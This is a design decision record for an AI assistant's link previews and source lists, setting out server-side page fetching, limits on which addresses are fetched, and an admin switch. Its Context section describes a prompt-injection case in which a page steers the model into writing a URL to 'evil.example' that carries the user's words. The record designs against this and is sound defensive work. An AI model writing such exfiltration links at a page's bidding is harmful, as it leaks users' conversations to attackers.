# ADR-0235: Where links lead, and where an answer comes from

- Status: Accepted (2026-12-28)
- Amends: ADR-0093 (what an answer shows besides text)
- Uses: ADR-0137 (ways out), ADR-0157 (switches of the instance), ADR-0180 (players of other sites)

## Context

A link in an answer was its words and nothing else. To know where it led, a person had to open it, and a list of sites was a list of names. The
pages that a request had read were in the details of its steps, one by one, among everything else it did.

A preview is easy to do badly. If the browser of the person reads the page, every site named in an answer learns that they read it, from where, and
when, without a click. If the server reads whatever address is in the answer, a page that steers the model can have it write
`https://evil.example/?q=<what the person said>`, and the preview sends it: nobody has to press anything.

## Decision

**The server reads the page, once, and keeps what it says of itself**: a title, a few words, the address of its picture and of its icon. The device
of the person calls no site. The page goes through the guard of the network (public addresses only, redirects included), over HTTPS, by the
person's way out for pages when they have one and never directly instead, for eight seconds and one megabyte at most, without a cookie.
Nothing of it runs. Its words are shown as plain text. Its picture and its icon are drawn again by the server, as those of an answer already are.

**An address is asked for only when the conversation gave it.** A page is read when a search or a page of the same conversation gave its
address, or when the person wrote it. For any other address, that the model wrote, only the home page of its site is read, and the
card says the name and the icon of the site, nothing of the page. A site learns nothing from a request for its home page.

**The card says the true site.** The host of the address is always on it, whatever the words of the link are.

**Among the words, a card on hover; one after another, cards in the answer.** A link in a sentence shows its card when the pointer or the keyboard
stays on it, and its page is read at that moment. A list whose items each begin with a link, or links alone on their lines, become cards: two on a
line where there is room, one on a phone, with the words that the answer said of each. The rule is one function (`packages/client/src/links.ts`)
that the web app and the phone share. Numbered lists, tasks and sentences stay as they were written.

**The sources are told by the server, from what the tools answered**: the pages opened, then the other results of the searches, those of the helpers
included. The assistant has no say in it. They are in the details of a request, not in its answer.

**The details of a request are read at a glance.** What was asked, how it stands and what it used are on the left, the map of its steps on the
right, and under them, over the whole width, what can be long: the plan, the sources, each action.

**One switch for the instance**, "Previews of links", on by default: an administrator who wants the server to read no page for this turns it off,
and links are links again. The sources stay, since they are read from what is already there.

## Consequences

- A site sees one visit of the server for each page of a request that is shown as a card, and none for a link nobody stays on.
- A page that refuses programs has no picture: its card has the words of the answer, or of the search, and its site.
- Eighty links at most are looked at for one request. A page that failed is not asked for again at once.
- What was read goes with the request, in a backup as when it is deleted.
- In an answer shared by link, in a chat app and in an email, links are plain links: nobody there has an account to read pages for.

## Rejected

- *A preview service.* It would learn every link of every answer.
- *Reading pages from the browser.* Most sites forbid it, and the others would learn who reads what.
- *Reading any address of the answer.* It is the leak described above, and a warning would not stop it.
- *A choice for each person.* What it costs and who sees the visit concern the server; the person only sees better links.
